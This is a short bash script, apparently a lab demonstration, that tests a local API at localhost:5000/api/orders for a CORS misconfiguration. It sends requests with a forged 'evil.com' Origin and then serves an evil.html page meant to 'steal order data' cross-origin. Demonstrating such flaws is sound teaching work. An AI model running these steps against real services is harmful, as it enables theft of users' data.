#!/usr/bin/env bash
echo "=== CORS Misconfiguration Attack ==="
echo ""

echo "--- Step 1: Check CORS headers with preflight from evil origin ---"
curl -s -D - -o /dev/null \
  -H "Origin: http://evil.com" \
  -H "Access-Control-Request-Method: GET" \
  -X OPTIONS \
  http://localhost:5000/api/orders
echo ""

echo "--- Step 2: Fetch data cross-origin (note Access-Control-Allow-Origin: *) ---"
curl -s -D - \
  -H "Origin: http://evil.com" \
  http://localhost:5000/api/orders
echo ""

echo "--- Step 3: Serve evil.html on port 8080 ---"
echo "Open http://localhost:8080/evil.html in a browser and click 'Steal Order Data'."
echo "Starting HTTP server..."
python3 -m http.server 8080
